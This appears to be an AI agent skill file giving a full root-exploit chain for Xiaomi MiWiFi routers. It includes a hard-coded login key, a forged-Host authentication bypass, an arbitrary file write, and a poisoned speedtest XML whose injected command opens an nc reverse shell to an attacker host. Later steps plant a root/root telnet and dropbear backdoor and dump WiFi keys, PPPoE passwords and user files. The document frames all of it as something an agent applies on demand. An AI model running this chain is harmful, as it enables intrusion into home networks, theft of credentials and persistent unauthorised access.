---
name: xiaomi-router-rce
description: Root shell on Xiaomi MiWiFi routers (RD05/R3G/R4A/AX3600 and Fate/Z firmware lineage) via luci API. Covers SCRAM-like login, SSRF token theft, c_upload arbitrary file write, speedtest XML command injection, and the full OpenWRTInvasion dropbear/telnet chain. Use when you have admin creds (or the default key) on a MiWiFi router and need a root shell, plaintext config dump, or LAN pivot.
---

# Xiaomi MiWiFi Router RCE

Get root on any Xiaomi router running the xiaoqiang/luci firmware (RD05, R3G, R4A, AX3600, and their Fate/Z-compiled variants). The whole chain is HTTP-only: login, write a poisoned speedtest XML into /tmp, trigger the speedtest daemon, get a reverse shell, drop busybox+dropbear for persistent telnet/ssh.

## When this applies

- You have the admin password (or it is the WiFi password, which on these routers is usually identical) and the device MAC.
- Target is on your LAN (192.168.x.1:80/8080). No WAN access needed.
- Firmware is the xiaoqiang lineage. Tell: login response contains `token`/`stok`, API paths under `/cgi-bin/luci/api/xqsystem/` and `/api/misystem/`.

## Step 0 — Credentials and key

The luci login is a SCRAM-like SHA256 construction. The `KEY` is embedded in the login page JS (`key: '...'`) and is the same across firmware builds of a given model family. For RD05/R4A era it is commonly:

```
KEY = a2ffa5c9be07488bbb04a3a47d3c5f6a
DEVID = <router LAN MAC, e.g. 30:e3:a4:7a:12:dc>
nonce = "0_" + DEVID + "_" + str(int(time.time())) + "_" + str(random.randint(0,9999))
password = sha256(nonce + sha256(ADMIN_PASS + KEY))
POST /cgi-bin/luci/api/xqsystem/login
  username=admin&password=<password>&logtype=2&nonce=<nonce>
-> {"token":"<stok>","code":0}
```

On RD05 the admin password equals the WiFi password. Pull it live from `/api/xqnetwork/wifi_detail_all` (field `password`) or `/api/misystem/status` after login.

## Step 1 — SSRF token theft (when POST login is flaky)

The luci dispatcher treats `ip == "127.0.0.1" and host == "localhost"` as remote and skips SDK auth. Forge the Host header:

```
GET /cgi-bin/luci/api/xqsystem/renew_token?ip=127.0.0.1
Host: localhost
-> {"token":"<fresh_stok>","code":0}
```

This bypasses the login POST entirely — useful because the FCGI backend on 128MB routers frequently 502s under load.

## Step 2 — Arbitrary file write via upload CGI

`/cgi-bin/upload` is a FastCGI endpoint (internal in nginx, reachable through `/uploadfile/cgi-bin`). It takes `target` (destination dir), `file_rename` (filename), and `backupType`. The `backupType` param, when non-empty, bypasses the `/userdisk/data/`, `/extdisks/`, `/userdisk/privacyData/` prefix whitelist, so `target` can be any path including `/tmp` or `/etc`.

```
POST /cgi-bin/upload?target=/tmp&file_rename=speedtest_urls.xml&backupType=x
multipart: file=@payload
-> fs.rename(filepath, "/tmp/speedtest_urls.xml")
```

Write both the poisoned XML and `script.sh` here. This is the reliable way to land files in /tmp; `c_upload` only accepts the pristine backup package structure and rejects extra members with error 1629.

## Step 3 — Speedtest XML command injection -> RCE

`download_speedtest` reads `/tmp/speedtest_urls.xml`, extracts `<item url="...">` values, and runs `os.execute('wget -q -O /dev/null ' .. url)`. The url is concatenated raw into the shell command, so a semicolon in the url is command injection.

Poisoned XML (type=2 item is the download class):

```xml
<?xml version="1.0"?>
<root>
  <class type="1"><item url="http://ATTACKER -q -O /dev/null"/></class>
  <class type="2"><item url="http://ATTACKER -q -O /dev/null;rm -f /tmp/pp;mkfifo /tmp/pp;((nc ATTACKER 4444 >/tmp/pp | /bin/sh -i 2>&1)>/tmp/pp &);exit;wget http://ATTACKER "/></class>
  <class type="3"><item uploadurl="http://www.taobao.com/"/></class>
</root>
```

Trigger the download path:

```
GET /cgi-bin/luci/;stok=<tok>/api/misystem/iperf
-> auto_speedtestd (127.0.0.1:1036) -> download_speedtest -> wget injection -> nc reverse shell
```

`iperf` returns `{"code":0}` even when the daemon is down, so verify the shell actually connects. If 1036 is closed (auto_speedtestd not running), start it via `/etc/init.d/auto_speedtest start` through any exec/initd endpoint, or hit `speedtest_cmd` which connects to 1036 directly.

## Step 4 — Persistent root shell

Once the reverse shell lands, run the OpenWRTInvasion script.sh pattern: pull `busybox-mipsel` and `dropbearStaticMipsel` from your attack machine over nc, set root/root, start `busybox telnetd -p 23` and `dropbear -p 22`. See `scripts/dropbear_payload.sh` and `scripts/tcp_file_server.py`.

```
ssh -oKexAlgorithms=+diffie-hellman-group1-sha1 -oHostKeyAlgorithms=+ssh-rsa -c 3des-cbc root@ROUTER
```

## Step 5 — Harvest

```
cat /etc/passwd
cat /etc/config/wireless          # WiFi PSK plaintext
cat /etc/config/network           # PPPoE username/password
uci show ab.settings              # speedtest config
ls /data; ls /userdisk/data       # user files, miio tokens, plugin configs
cat /tmp/speedtest.log            # injection proof
```

The config backup (`/api/misystem/c_upload` with the pristine `config_backup.tar.gz`) returns decrypted JSON of mi_basic_info/mi_network_info/mi_wifi_info/mi_lan_info — WiFi password, PPPoE creds, LAN DHCP, all plaintext.

## Fate/Z bytecode

Xiaomi compiles its lua controllers to a custom `Fate/Z` format (magic `1b 46 61 74 65 2f 5a 1b`), not standard lua 5.x bytecode. luac cannot read it. Strings are XOR-encoded with a per-string single-byte key (different key per string). Known keys: misns.lua `wifi_access` decodes with 0xd3; misystem.lua `iperf` with 0x0b, `c_upload` with 0xac. `scripts/fate3.py` parses the proto structure; `scripts/fate_keybreak.py` brute-forces the per-string key by maximizing printable+letter score.

## Hard-won constraints

- 128MB RAM: hammering the API (100+ endpoint enumeration) OOM-kills the FCGI backend. nginx keeps serving static pages (200) while all `/api/` POSTs 502. Wait for procd respawn or use SSRF renew_token (GET, lighter).
- `c_upload` only accepts the exact pristine backup package (cfg_backup.des + cfg_backup.mbu, ustar format). Extra tar members -> error 1629 "解压失败". Use the upload CGI (Step 2) for arbitrary /tmp writes instead.
- `iperf` returns code:0 unconditionally. The reverse shell may not connect if auto_speedtestd is dead. Check port 1036.
- CVE-2018-13023 (`misns/wifi_access` timeout injection) is patched on 2024 RD05 firmware — returns code:0 but does not execute. Use the speedtest XML path instead.
- The router may broadcast multiple SSIDs (rusuzu/subaru/rd05_minet_d42d on the same BSSID). Any of them reaches the same 192.168.31.1 backend.

## Scripts

- `scripts/openwrtinvasion_ref.py` — reference OpenWRTInvasion RCE (login, c_upload tar, netspeed trigger).
- `scripts/dropbear_payload.sh` — busybox telnetd + dropbear ssh, pulls binaries over nc from attack machine.
- `scripts/tcp_file_server.py` — serve busybox/dropbear to the router over nc.
- `scripts/speedtest_urls_template.xml` — poisoned speedtest XML with nc reverse shell in type=2 item.
- `scripts/fate3.py` — Fate/Z proto parser, renders pseudo-lua.
- `scripts/fate_keybreak.py` — per-string XOR key brute-forcer for Fate/Z bytecode.
